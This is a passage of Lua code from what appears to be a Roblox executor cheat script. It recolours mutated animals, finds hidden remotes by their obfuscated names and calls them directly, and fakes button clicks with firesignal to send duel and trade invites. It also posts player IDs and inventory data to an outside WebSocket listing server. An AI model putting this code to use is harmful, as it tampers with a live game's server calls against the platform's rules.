		local v556 = t1.diamondSettings2[p104]

		if v556 then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local MaterialVariant = v.MaterialVariant

						if MaterialVariant ~= "Strawberry Stud Light" then
							if MaterialVariant ~= "Strawberry Stud Dark" then
								local attribute = v:GetAttribute(("%*Color"):format(p104)) or v:GetAttribute("Color")
								local v561 = v556[math.clamp(tonumber(attribute or 1) or 1, 1, #v556)] or v556[1]

								if not v561 then
									return
								end

								local SurfaceAppearance = v:FindFirstChildOfClass("SurfaceAppearance")

								if SurfaceAppearance then
									SurfaceAppearance:Destroy()

									if MutationSurfaces then
										local clone = MutationSurfaces:Clone()

										if p104 == "Divine" then
											clone.Color = v556[1] or v561
										else
											clone.Color = v561
										end

										clone.Parent = v
									end
								else
									v.Color = v561
								end

								if v:GetAttribute("Neon") then
									v.Material = Enum.Material.Neon
								end

								return
							end
						end

						v.MaterialVariant = p104 .. " Strawberry Stud Light"
					end)
				end
			end
		end

		if p104 == "Galaxy" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						if (v:GetAttribute("GalaxyColor") or v:GetAttribute("Color") or 1) == 1 then
							v.Material = Enum.Material.Neon
						end

						v.MaterialVariant = "Galaxy Stud"
					end)
				end
			end
		elseif p104 == "Lava" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local attribute = v:GetAttribute("LavaColor") or v:GetAttribute("Color")

						if (attribute or 1) == 1 then
							v.Material = Enum.Material.Neon
						end
					end)
				end
			end
		elseif p104 == "YinYang" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local attribute = v:GetAttribute("YinYangColor") or v:GetAttribute("Color") or 1

						if attribute == 3 or attribute == 4 then
							v.Material = Enum.Material.Neon
						end
					end)
				end
			end
		elseif p104 == "Divine" then
			local attribute = p102:GetAttribute("EmissiveStrength") or 2

			for _, v in p102:GetDescendants() do
				if v:IsA("SurfaceAppearance") then
					pcall(function()
						v.EmissiveStrength = attribute
					end)
				end

				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local attribute2 = v:GetAttribute("DivineColor") or v:GetAttribute("Color") or 1

						if attribute2 == 2 then
							v.Material = Enum.Material.Neon
						end

						if not v:GetAttribute("Divine*MaterialMode") then
							p102:GetAttribute("Divine*MaterialMode")
						end

						if v:GetAttribute("Divine*Stud") == false then
							v.MaterialVariant = ""
						elseif v.MaterialVariant == "Custom Stud" or v:GetAttribute("Divine*Stud") == true then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Divine Stud"
						elseif attribute2 ~= 2 and attribute2 ~= 6 then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Divine Stud"
						end
					end)
				end
			end
		elseif p104 == "Radioactive" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local attribute = v:GetAttribute("RadioactiveColor") or v:GetAttribute("Color") or 1

						if attribute == 2 then
							v.Material = Enum.Material.Neon
						end

						if v:GetAttribute("Radioactive*Stud") == false then
							v.MaterialVariant = ""
						elseif v.MaterialVariant == "Custom Stud" or v:GetAttribute("Radioactive*Stud") == true then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Radioactive Stud"
						elseif attribute ~= 2 and attribute ~= 6 then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Radioactive Stud"
						end
					end)
				end
			end
		elseif p104 == "Crystal" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local attribute = v:GetAttribute("CrystalColor") or v:GetAttribute("Color") or 1

						if attribute == 2 then
							v.Material = Enum.Material.Neon
						end

						if v:GetAttribute("Crystal*Stud") == false then
							v.MaterialVariant = ""
						elseif v.MaterialVariant == "Custom Stud" then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Crystal Stud"
						elseif v:GetAttribute("Radioactive*Stud") == true then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Crystal Stud"
						elseif attribute ~= 2 and attribute ~= 6 then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Crystal Stud"
						end
					end)
				end
			end
		elseif p104 == "Cursed" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local attribute = v:GetAttribute("CursedColor") or v:GetAttribute("Color") or 1

						if attribute == 2 then
							v.Material = Enum.Material.Neon
						end

						if v:GetAttribute("Cursed*Stud") == false then
							v.MaterialVariant = ""
						elseif v.MaterialVariant == "Custom Stud" or v:GetAttribute("Cursed*Stud") == true or attribute ~= 2 and attribute ~= 6 then
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Cursed Stud"
							v.Color = Color3.fromRGB(255, 23, 23)
						end

						local SurfaceAppearance = v:FindFirstChildOfClass("SurfaceAppearance")

						if SurfaceAppearance then
							if not v:GetAttribute("Cursed*IgnoreSurfaceColor") then
								SurfaceAppearance.Color = Color3.fromRGB(255, 23, 23)
							end

							if v:GetAttribute("IgnoreSurface") then
								SurfaceAppearance:Destroy()
							end
						end
					end)
				end
			end
		elseif p104 == "Cyber" then
			for _, v in p102:GetDescendants() do
				if v:IsA("BasePart") and v.Transparency ~= 1 and not v:GetAttribute("IgnoreColor") then
					pcall(function()
						local v588 = tonumber(v:GetAttribute("Cyber*Color") or v:GetAttribute("Color") or 1) or 1
						local SurfaceAppearance = v:FindFirstChildOfClass("SurfaceAppearance")

						if v:GetAttribute("Eyes") then
							v.Color = Color3.fromRGB(62, 155, 255)
							v.Transparency = 0.25
							v.Material = Enum.Material.Neon

							return
						end

						if v588 == 7 then
							v.Material = Enum.Material.Neon
						elseif v588 == 4 then
							v.Transparency = 0.5
							v.Material = Enum.Material.SmoothPlastic
							v.MaterialVariant = "Tech Stud"
							v.Color = Color3.fromRGB(62, 155, 255)
						elseif v588 == 3 then
							v.Material = Enum.Material.Glass
							v.Transparency = 0.5

							if not (SurfaceAppearance or v.ClassName ~= "MeshPart") then
								Instance.new("SurfaceAppearance").Parent = v
							end
						elseif v588 == 1 then
							v.Material = Enum.Material.Glass
							v.Transparency = 0.25

							if not (SurfaceAppearance or v.ClassName ~= "MeshPart") then
								Instance.new("SurfaceAppearance").Parent = v
							end
						end

						local SurfaceAppearance2 = v:FindFirstChildOfClass("SurfaceAppearance")

						if SurfaceAppearance2 then
							local v591 = v.Size.X * v.Size.Y * v.Size.Z

							v.Transparency = 0
							v.Material = Enum.Material.Neon
							SurfaceAppearance2.AlphaMode = Enum.AlphaMode.Overlay
							SurfaceAppearance2.EmissiveTint = Color3.fromRGB(255, 255, 255)

							if v591 > 3 then
								SurfaceAppearance2.Color = Color3.fromRGB(35, 75, 115)
								SurfaceAppearance2.EmissiveStrength = 50
							else
								SurfaceAppearance2.Color = Color3.fromRGB(0, 25, 30)
								SurfaceAppearance2.EmissiveStrength = 25
							end
						end
					end)
				end
			end
		end
	end

	if Vfx then
		local VfxInstance = p102:FindFirstChild("VfxInstance")

		if VfxInstance then
			for _, v in Vfx:GetChildren() do
				pcall(function()
					v:Clone().Parent = VfxInstance
				end)
			end
		end
	end
end
applyMutationEffects = function(p105, p106, p107)
	if p106 then
		if p106 ~= "None" then
			t1.applyAnimalMutationAppearance(p105, p107 or p105.Name, p106)

			return
		end
	end
end

do
	t1.createTraitBadges = function(p108, p109)
		if p108 then
			if type(p108) == "table" and #p108 ~= 0 then
				local Frame = Instance.new("Frame")

				Frame.Size = UDim2.new(0, 0, 0, 22)
				Frame.BackgroundTransparency = 1
				Frame.AutomaticSize = Enum.AutomaticSize.X
				Frame.ZIndex = 2000
				Frame.Parent = p109

				local UIListLayout = Instance.new("UIListLayout")

				UIListLayout.FillDirection = Enum.FillDirection.Horizontal
				UIListLayout.Padding = UDim.new(0, 3)
				UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
				UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
				UIListLayout.Parent = Frame

				for _, v in ipairs(p108) do
					local v599 = t1.ballSettings[v]

					if v599 and v599.Icon then
						local ImageLabel = Instance.new("ImageLabel")

						ImageLabel.Size = UDim2.new(0, 18, 0, 18)
						ImageLabel.Image = v599.Icon
						ImageLabel.BackgroundTransparency = 1
						ImageLabel.ZIndex = 2000
						ImageLabel.Parent = Frame

						local TextLabel = Instance.new("TextLabel")

						TextLabel.Size = UDim2.new(0, 90, 0, 22)
						TextLabel.Position = UDim2.new(0, -40, 1, 2)
						TextLabel.Text = v599.Display
						TextLabel.TextSize = 10
						TextLabel.TextColor3 = Color3.new(1, 1, 1)
						TextLabel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
						TextLabel.BackgroundTransparency = 0.2
						TextLabel.BorderSizePixel = 0
						TextLabel.Visible = false
						TextLabel.ZIndex = 3000
						TextLabel.Parent = ImageLabel

						local UICorner = Instance.new("UICorner")

						UICorner.CornerRadius = UDim.new(0, 4)
						UICorner.Parent = TextLabel
						ImageLabel.MouseEnter:Connect(function()
							TextLabel.Visible = true
							TextLabel.ZIndex = 3000

							if TextLabel.Parent then
								TextLabel.Parent.ZIndex = 3000
							end
						end)
						ImageLabel.MouseLeave:Connect(function()
							TextLabel.Visible = false
						end)
					end
				end

				return
			end
		end
	end
end

t1.Net = game.ReplicatedStorage.Packages.Net
t1.scannedSettings = {
	scanned = false,
	duelRemote = nil,
	tradeRemote = nil
}
t1.matchesRemoteServiceName = function(p110)
	if not p110 or type(p110) ~= "string" then
		return false
	end

	local match = p110:match("^RF/(.+)$") or p110

	return #match >= 32 and not match:find("/")
end
t1.findServiceRemote = function(p111)
	local children = t1.Net:GetChildren()
	local v605

	for i, child in ipairs(children) do
		if child.Name == "RF/" .. p111 then
			v605 = i

			break
		end
	end

	if not v605 then
		return nil
	end

	for i = 1, 5 do
		local v609 = v605 - i

		if v609 >= 1 then
			local v610 = children[v609]

			if v610 and v610:IsA("RemoteFunction") and t1.matchesRemoteServiceName(v610.Name) then
				return v610
			end
		end

		local v611 = v605 + i

		if not (v611 <= #children) then
			continue
		end

		local v612 = children[v611]

		if v612 and v612:IsA("RemoteFunction") and t1.matchesRemoteServiceName(v612.Name) then
			return v612
		end
	end

	return nil
end
t1.cacheInvitationRemotes = function()
	if t1.scannedSettings.scanned then
		return true
	end

	t1.scannedSettings.duelRemote = t1.findServiceRemote("uelsMachineService/Invite")
	t1.scannedSettings.tradeRemote = t1.findServiceRemote("radeService/Invite")
	t1.scannedSettings.scanned = true

	if t1.scannedSettings.duelRemote then
		print("✅ Duel Remote guardado:", t1.scannedSettings.duelRemote.Name)
	end

	if t1.scannedSettings.tradeRemote then
		print("✅ Trade Remote guardado:", t1.scannedSettings.tradeRemote.Name)
	end

	return t1.scannedSettings.duelRemote ~= nil or t1.scannedSettings.tradeRemote ~= nil
end

do
	t1.sendDuelInvitationThroughGui = function(p112)
		if not p112 or p112 == "" then
			return false, "Invalid username"
		end

		local ok, result = pcall(function()
			local PlayerGui = Players.LocalPlayer:WaitForChild("PlayerGui", 2)

			if not PlayerGui then
				return false, "PlayerGui no encontrado"
			end

			local DuelsMachinePlayerList = PlayerGui:FindFirstChild("DuelsMachinePlayerList")

			if not DuelsMachinePlayerList then
				return false, "GUI de Duelos no encontrada"
			end

			local DuelsMachinePlayerList2 = DuelsMachinePlayerList:FindFirstChild("DuelsMachinePlayerList")

			if not DuelsMachinePlayerList2 then
				return false, "Contenedor de Duelos no encontrado"
			end

			local SearchFrame = DuelsMachinePlayerList2:FindFirstChild("SearchFrame")
			local SearchBox = SearchFrame and SearchFrame:FindFirstChild("SearchBox")

			if not SearchBox or not SearchBox:IsA("TextBox") then
				return false, "Search box not found"
			end

			local GlobalList = DuelsMachinePlayerList2:FindFirstChild("GlobalList")

			if not GlobalList then
				return false, "Lista de jugadores no encontrada"
			end

			SearchBox.Text = ""
			task.wait(0.2)
			SearchBox.Text = p112
			pcall(function()
				firesignal(SearchBox.FocusLost, true)
			end)
			task.wait(1.5)

			local v621 = string.lower(p112)

			for _, child in ipairs(GlobalList:GetChildren()) do
				if child.Name then
					local Name = child.Name

					if string.lower(Name:match("^(.+)_%d+$") or Name) ~= v621 then
						continue
					end

					local Send
					local Fill = child:FindFirstChild("Fill")

					if Fill then
						Send = Fill:FindFirstChild("Send")
					end

					if Send and (Send:IsA("ImageButton") or Send:IsA("TextButton")) then
						firesignal(Send.MouseButton1Click)
						firesignal(Send.Activated)

						return true, "Invite sent"
					end

					print("[Duel] ERROR: Send button no encontrado en", child.Name)

					if Fill then
						for _ in ipairs(Fill:GetChildren()) do
						end
					end

					return false, "Jugador no encontrado en la lista"
				end
			end

			return false, "Jugador no encontrado en la lista"
		end)

		if ok then
			return true, "Success"
		end

		return false, "Fallback error: " .. tostring(result)
	end
end

t1.sendTradeInvitationThroughGui = function(p113)
	if p113 then
		if p113 ~= "" then
			local ok, result = pcall(function()
				local PlayerGui = Players.LocalPlayer:WaitForChild("PlayerGui", 2)

				if not PlayerGui then
					return false, "PlayerGui no encontrado"
				end

				local TradePlayerList = PlayerGui:FindFirstChild("TradePlayerList")

				if not TradePlayerList then
					return false, "GUI de Trades no encontrada"
				end

				local TradePlayerList2 = TradePlayerList:FindFirstChild("TradePlayerList")

				if not TradePlayerList2 then
					return false, "Contenedor de Trades no encontrado"
				end

				local Sections = TradePlayerList2:FindFirstChild("Sections")

				if not Sections then
					return false, "Trades section not found"
				end

				local Players2 = Sections:FindFirstChild("Players")

				if not Players2 then
					return false, "Players section not found"
				end

				local SearchFrame = Players2:FindFirstChild("SearchFrame")
				local SearchBox = SearchFrame and SearchFrame:FindFirstChild("SearchBox")

				if not SearchBox or not SearchBox:IsA("TextBox") then
					return false, "Search box not found"
				end

				local List = Players2:FindFirstChild("List")

				if not List then
					return false, "Lista de jugadores no encontrada"
				end

				SearchBox.Text = ""
				task.wait(0.2)
				SearchBox.Text = p113
				pcall(function()
					firesignal(SearchBox.FocusLost, true)
				end)
				task.wait(1.5)

				local v638 = string.lower(p113)

				for _, child in ipairs(List:GetChildren()) do
					if child.Name then
						local Name = child.Name

						if string.lower(Name:match("^(.+)_%d+$") or Name) ~= v638 then
							continue
						end

						local Send
						local Fill = child:FindFirstChild("Fill")

						if Fill then
							Send = Fill:FindFirstChild("Send")
						end

						if Send and (Send:IsA("ImageButton") or Send:IsA("TextButton")) then
							firesignal(Send.MouseButton1Click)
							firesignal(Send.Activated)

							return true, "Solicitud enviada"
						end

						print("[Trade] ERROR: Send button no encontrado en", child.Name)

						if Fill then
							for _ in ipairs(Fill:GetChildren()) do
							end
						end

						return false, "Jugador no encontrado en la lista"
					end
				end

				return false, "Jugador no encontrado en la lista"
			end)

			if ok then
				return true, "Success"
			end

			return false, "Fallback error: " .. tostring(result)
		end
	end

	return false, "Invalid username"
end
t1.sendDuelInvitationOptimized = function(p114, p115)
	if not t1.scannedSettings.scanned then
		t1.cacheInvitationRemotes()
	end

	if t1.scannedSettings.duelRemote and pcall(function()
		return t1.scannedSettings.duelRemote:InvokeServer(p114)
	end) then
		showBloomRequestNotification("duelo")

		return true
	end

	local v645, v646 = t1.sendDuelInvitationThroughGui(p115)

	if v645 then
		showBloomRequestNotification("duelo")

		return true
	end

	showNotification("❌ Duel Failed", v646, 4, true)

	return false
end

do
	t1.sendTradeRequestOptimized = function(p116, p117)
		if not t1.scannedSettings.scanned then
			t1.cacheInvitationRemotes()
		end

		if t1.scannedSettings.tradeRemote and pcall(function()
			return t1.scannedSettings.tradeRemote:InvokeServer("afb005f9-6e81-4e0a-8bb0-3555938a9658", p116)
		end) then
			showBloomRequestNotification("trade")

			return true
		end

		local v647, v648 = t1.sendTradeInvitationThroughGui(p117)

		if v647 then
			showBloomRequestNotification("trade")

			return true
		end

		showNotification("❌ Trade Failed", v648, 4, true)

		return false
	end
end

_G.sendDuelInvitationOptimized = t1.sendDuelInvitationOptimized
_G.sendTradeRequestOptimized = t1.sendTradeRequestOptimized
task.spawn(function()
	task.wait(2)
	t1.cacheInvitationRemotes()
end)
t1.findLocalPlayerPlot = function()
	if _lockedPlot and _lockedPlot.Parent then
		return _lockedPlot
	end

	_lockedPlot = nil

	local Plots = workspace:FindFirstChild("Plots")

	if not Plots then
		warn("[getMyPlot] No existe workspace.Plots")

		return nil
	end

	local Character = LocalPlayer.Character
	local HumanoidRootPart = Character and Character:FindFirstChild("HumanoidRootPart")

	if not HumanoidRootPart then
		warn("[getMyPlot] HumanoidRootPart not found")

		return nil
	end

	local v652
	local huge = math.huge

	for _, child in ipairs(Plots:GetChildren()) do
		local Spawn = child:FindFirstChild("Spawn")

		if Spawn and Spawn:IsA("BasePart") then
			local Magnitude = (Spawn.Position - HumanoidRootPart.Position).Magnitude

			if Magnitude < huge then
				huge = Magnitude
				v652 = child
			end
		end
	end

	if v652 then
		_lockedPlot = v652
		print("[getMyPlot] Plot detectado:", v652.Name, "distancia:", math.floor(huge))
	end

	return v652
end
t1.findTextInObject = function(p118)
	if not p118 then
		return nil
	end

	if (p118:IsA("TextLabel") or p118:IsA("TextButton") or p118:IsA("TextBox")) and p118.Text ~= "" then
		return p118.Text
	end

	for _, descendant in ipairs(p118:GetDescendants()) do
		if not (descendant:IsA("TextLabel") or descendant:IsA("TextButton")) and not descendant:IsA("TextBox") then
			continue
		end

		if descendant.Text ~= "" then
			return descendant.Text
		end
	end

	return nil
end
t1.findFirstNamedDescendant = function(p119, p120)
	if not p119 then
		return nil
	end

	for _, v in ipairs(p120) do
		local v662 = p119:FindFirstChild(v, true)

		if v662 then
			return v662
		end
	end

	return nil
end
t1.readAnimalDisplayName = function(p121)
	local v663 = t1.findFirstNamedDescendant(p121, {
		"DisplayName",
		"Name",
		"Title"
	})

	return t1.findTextInObject(v663) or "Desconocido"
end

do
	t1.readAnimalGeneration = function(p122)
		local v664 = t1.findFirstNamedDescendant(p122, {
			"Generation",
			"Gen",
			"Cash",
			"Income"
		})

		return t1.findTextInObject(v664) or "Desconocido"
	end
end

t1.extractAssetIdentifier = function(p123)
	if type(p123) == "string" then
		return p123:match("rbxassetid://(%d+)") or p123:match("[?&]id=(%d+)") or p123:match("(%d+)")
	end

	return nil
end
t1.entries16 = {}

for k, ballSetting in pairs(t1.ballSettings) do
	if type(ballSetting) == "table" then
		local v667 = t1.extractAssetIdentifier(ballSetting.Icon)

		if v667 then
			t1.entries16[v667] = {
				name = k,
				display = ballSetting.Display or k,
				data = ballSetting
			}
		end
	end
end

do
	t1.buildTraitCatalog = function(p124)
		local t24 = {}
		local t25 = {}
		local t26 = {}

		if type(p124) ~= "table" then
			return "None", t25
		end

		for _, v in ipairs(p124) do
			local imageId

			if type(v) == "table" then
				imageId = v.imageId or v.image or v.Icon
			elseif type(v) == "string" then
				imageId = v
			end

			local v674 = t1.extractAssetIdentifier(imageId)
			local v675 = v674 and t1.entries16[v674]

			if v675 and not t26[v675.name] then
				t26[v675.name] = true
				table.insert(t24, v675.display)
				table.insert(t25, {
					name = v675.name,
					display = v675.display,
					imageId = v674,
					icon = v675.data.Icon,
					color = v675.data.Color
				})
			elseif v674 and not t26["unknown_" .. v674] then
				t26["unknown_" .. v674] = true
				table.insert(t25, {
					name = nil,
					display = nil,
					imageId = v674,
					unknown = true
				})
				warn("[resolveTraits] Trait no reconocido. Image ID:", v674)
			end
		end

		if #t24 == 0 then
			return "None", t25
		end

		return table.concat(t24, ", "), t25
	end
end

t1.readAnimalTraits = function(p125)
	local Traits = p125:FindFirstChild("Traits", true)

	if not Traits then
		return {}
	end

	local t27 = {}
	local t28 = {}

	for _, child in ipairs(Traits:GetChildren()) do
		if child.Name == "Template" and child:IsA("GuiObject") and child.Visible then
			local ImageLabel

			if child:IsA("ImageLabel") or child:IsA("ImageButton") then
				ImageLabel = child
			else
				ImageLabel = child:FindFirstChildWhichIsA("ImageLabel", true) or child:FindFirstChildWhichIsA("ImageButton", true)
			end

			if ImageLabel and ImageLabel.Visible and ImageLabel.Image ~= "" then
				local v682 = t1.extractAssetIdentifier(ImageLabel.Image)

				if v682 and not t28[v682] then
					t28[v682] = true
					table.insert(t27, {
						name = child.Name,
						imageId = v682,
						image = ImageLabel.Image,
						object = ImageLabel
					})
				end
			end
		end
	end

	return t27
end
t1.normalizeSearchText = function(p126)
	if type(p126) == "string" then
		return p126:lower():gsub("%s+", " "):match("^%s*(.-)%s*$")
	end

	return ""
end
t1.parseGenerationAmount = function(p127)
	if type(p127) ~= "string" then
		return nil
	end

	local match, v684 = p127:gsub("%$", ""):gsub(",", ""):gsub("/s", ""):gsub("%s+", ""):upper():match("([%d%.]+)([KMBTQ]?)")
	local v685 = tonumber(match)

	if v685 then
		return v685 * (({
			K = 1000,
			M = 1000000,
			B = 1e9,
			T = 1e12,
			Q = 1e15
		})[v684] or 1)
	end

	return nil
end
t1.doesAnimalNameMatch = function(p128, p129, p130)
	local v686 = t1.normalizeSearchText(p128)
	local v687 = t1.normalizeSearchText(p129)

	if v686 == v687 then
		return true
	end

	local Animals = t1.Animals and t1.Animals[p128]

	if Animals then
		if t1.normalizeSearchText(Animals.DisplayName or Animals.Name or p128) == v687 then
			return true
		end
	end

	if p130 then
		if t1.normalizeSearchText(p130.Name) == v686 then
			return true
		end

		local Model = p130:FindFirstAncestorOfClass("Model")

		if Model and t1.normalizeSearchText(Model.Name) == v686 then
			return true
		end
	end

	return false
end

do
	t1.isPointInsidePart = function(p131, p132)
		if typeof(p131) ~= "Vector3" then
			return false
		end

		if not p132 or not p132:IsA("BasePart") then
			return false
		end

		local v690 = p132.CFrame:PointToObjectSpace(p131)
		local v691 = p132.Size * 0.5

		return math.abs(v690.X) <= v691.X and math.abs(v690.Y) <= v691.Y and math.abs(v690.Z) <= v691.Z
	end
end

do
	t1.readAnimalMutation = function(p133)
		local v692 = t1.findFirstNamedDescendant(p133, {
			"Mutation",
			"Mutations",
			"MutationLabel"
		})

		return t1.findTextInObject(v692) or "None"
	end
end

t1.collectAnimalListingData = function(p134)
	local v693 = t1.findLocalPlayerPlot()

	if not v693 then
		warn("[getAnimalFullData] Plot not found")

		return nil
	end

	local StealHitbox = v693:FindFirstChild("StealHitbox", true)

	if not StealHitbox or not StealHitbox:IsA("BasePart") then
		warn("[getAnimalFullData] No existe StealHitbox en:", v693:GetFullName())

		return nil
	end

	local Debris = workspace:FindFirstChild("Debris")

	if not Debris then
		warn("[getAnimalFullData] No existe workspace.Debris")

		return nil
	end

	for _, child in ipairs(Debris:GetChildren()) do
		if child.Name ~= "FastOverheadTemplate" then
			continue
		end

		local SurfaceGui = child:FindFirstChildWhichIsA("SurfaceGui", true)
		local Adornee = SurfaceGui and SurfaceGui.Adornee

		if SurfaceGui and Adornee and Adornee:IsA("BasePart") and t1.isPointInsidePart(Adornee.Position, StealHitbox) then
			local v700 = t1.readAnimalDisplayName(SurfaceGui)
			local v701 = t1.readAnimalMutation(SurfaceGui)
			local v702 = t1.readAnimalGeneration(SurfaceGui)

			if not (v700 ~= "Desconocido" and v702 ~= "Desconocido" and v701 ~= "Desconocido" and t1.doesAnimalNameMatch(p134, v700, Adornee)) then
				continue
			end

			local v703 = t1.readAnimalTraits(SurfaceGui)
			local v704, v705 = t1.buildTraitCatalog(v703)
			local Animals = t1.Animals and t1.Animals[p134]

			return {
				name = v700,
				modelName = p134,
				rarity = Animals and Animals.Rarity or "Unknown",
				genValue = t1.parseGenerationAmount(v702),
				genText = v702,
				mutation = v701 ~= "" and v701 or "None",
				traits = v704,
				traitsData = v705,
				slot = Adornee.Name,
				adornee = Adornee,
				position = Adornee.Position,
				template = child
			}
		end
	end

	return nil
end
sendAnimalToPvPAPI = function(p135)
	if not t1.tryBeginListing() then
		return false
	end

	if t1.isPremiumUsername(LocalPlayer.Name) then
		t1.rememberPremiumListing(LocalPlayer.Name)
	end

	local v707 = t1.collectAnimalListingData(p135)
	local t29 = {
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animal = p135,
		animalDisplayName = v707 and v707.name or p135,
		rarity = v707 and v707.rarity or "Unknown",
		genValue = v707 and v707.genValue or 0,
		genText = v707 and v707.genText or "$0/s",
		mutation = v707 and v707.mutation or "None",
		traits = v707 and v707.traits or "None",
		timestamp = os.time()
	}
	local t30 = {
		id = "pending_" .. tostring(os.time()) .. "_" .. tostring(math.random(10000, 99999)),
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animal = p135,
		animalDisplayName = v707 and v707.name or p135,
		rarity = v707 and v707.rarity or "Unknown"
	}

	t30.genText = v707 and v707.genText or "$0/s"
	t30.mutation = v707 and v707.mutation or "None"
	t30.traits = v707 and v707.traits or "None"
	t30.timestamp = os.time()
	t30.genValue = v707 and v707.genValue or 0
	table.insert(t1.pvpListings, 1, t30)

	if #t1.pvpListings > 24 then
		table.remove(t1.pvpListings)
	end

	if not t1.isInterfacePaused and t1.isPvpFinderOpen and t1.parent11 then
		updatePlayersListIncremental()
	end

	if not t1.isSocketConnected then
		showNotification("📌 Saved locally", "No server — post shown locally only", 3, true)

		return false
	end

	local Send = t1.socketConnection and (t1.socketConnection.Send or t1.socketConnection.send)

	if not Send then
		showNotification("❌ Error", "WebSocket does not support sending", 3, true)

		return false
	end

	local json = HttpService:JSONEncode({
		type = "new_duel",
		data = t29
	})
	local ok, result = pcall(function()
		Send(t1.socketConnection, json)
	end)

	if ok then
		showNotification("✅ Duelo Publicado", string.format("%s added to the list", p135), 2)

		return true
	end

	showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)

	return false
end

do
	sendAnimalToTradeAPI = function(p136)
		if not t1.tryBeginListing() then
			return false
		end

		if t1.isPremiumUsername(LocalPlayer.Name) then
			t1.rememberPremiumListing(LocalPlayer.Name)
		end

		local v714 = t1.collectAnimalListingData(p136)

		if not t1.isSocketConnected then
			showNotification("❌ WebSocket Error", "No server connection", 3, true)

			return false
		end

		local v715 = "local_" .. tostring(os.time()) .. "_" .. tostring(math.random(10000, 99999))

		t1.cachedAnimalAssets[v715] = true

		local t31 = {
			userId = LocalPlayer.UserId,
			username = LocalPlayer.Name,
			animal = p136,
			status = "looking",
			animalDisplayName = v714 and v714.name or p136,
			rarity = v714 and v714.rarity or "Unknown",
			genValue = v714 and v714.genValue or 0,
			genText = v714 and v714.genText or "$0/s",
			mutation = v714 and v714.mutation or "None",
			traits = v714 and v714.traits or "None",
			timestamp = os.time()
		}

		table.insert(t1.tradeListings, 1, {
			id = v715,
			userId = LocalPlayer.UserId,
			username = LocalPlayer.Name,
			animal = p136,
			status = "looking",
			animalDisplayName = v714 and v714.name or p136,
			rarity = v714 and v714.rarity or "Unknown",
			genText = v714 and v714.genText or "$0/s",
			mutation = v714 and v714.mutation or "None",
			traits = v714 and v714.traits or "None",
			timestamp = os.time()
		})

		if #t1.tradeListings > 24 then
			table.remove(t1.tradeListings)
		end

		if not t1.isInterfacePaused and t1.isTradeFinderOpen and t1.parent12 then
			updateTradePlayersListIncremental()
		end

		local Send = t1.socketConnection.Send or t1.socketConnection.send

		if not Send then
			showNotification("❌ Error", "WebSocket does not support sending", 3, true)
			t1.cachedAnimalAssets[v715] = nil

			return false
		end

		local json = HttpService:JSONEncode({
			type = "new_trade",
			data = t31
		})
		local ok, result = pcall(function()
			Send(t1.socketConnection, json)
		end)

		if ok then
			t1.cachedAnimalAssets[v715] = nil

			return true
		end

		showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)
		t1.cachedAnimalAssets[v715] = nil

		return false
	end
end

sendSkinToPvPAPI = function(p137)
	if not t1.tryBeginListing() then
		return false
	end

	if t1.isPremiumUsername(LocalPlayer.Name) then
		t1.rememberPremiumListing(LocalPlayer.Name)
	end

	if not t1.isSocketConnected then
		showNotification("❌ WebSocket Error", "No server connection", 3, true)

		return false
	end

	local t32 = {
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animal = p137,
		animalDisplayName = "✨ " .. p137 .. " (Skin)",
		rarity = "Skin",
		genText = "🌟 Skin",
		mutation = "None",
		traits = "None",
		type = "skin",
		timestamp = os.time()
	}

	table.insert(t1.pvpListings, 1, {
		id = "pending_skin_" .. tostring(os.time()) .. "_" .. tostring(math.random(10000, 99999)),
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animal = p137,
		animalDisplayName = "✨ " .. p137 .. " (Skin)",
		rarity = "Skin",
		genText = "🌟 Skin",
		mutation = "None",
		traits = "None",
		timestamp = os.time()
	})

	if #t1.pvpListings > 24 then
		table.remove(t1.pvpListings)
	end

	if not t1.isInterfacePaused and t1.isPvpFinderOpen and t1.parent11 then
		updatePlayersListIncremental()
	end

	local Send = t1.socketConnection.Send or t1.socketConnection.send

	if not Send then
		showNotification("❌ Error", "WebSocket does not support sending", 3, true)

		return false
	end

	local json = HttpService:JSONEncode({
		type = "new_duel",
		data = t32
	})
	local ok, result = pcall(function()
		Send(t1.socketConnection, json)
	end)

	if ok then
		showNotification("✅ Skin Publicada", string.format("%s added to the PvP list", p137), 2)

		return true
	end

	showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)

	return false
end

do
	sendSkinToTradeAPI = function(p138)
		if not t1.tryBeginListing() then
			return false
		end

		if t1.isPremiumUsername(LocalPlayer.Name) then
			t1.rememberPremiumListing(LocalPlayer.Name)
		end

		if not t1.isSocketConnected then
			showNotification("❌ WebSocket Error", "No server connection", 3, true)

			return false
		end

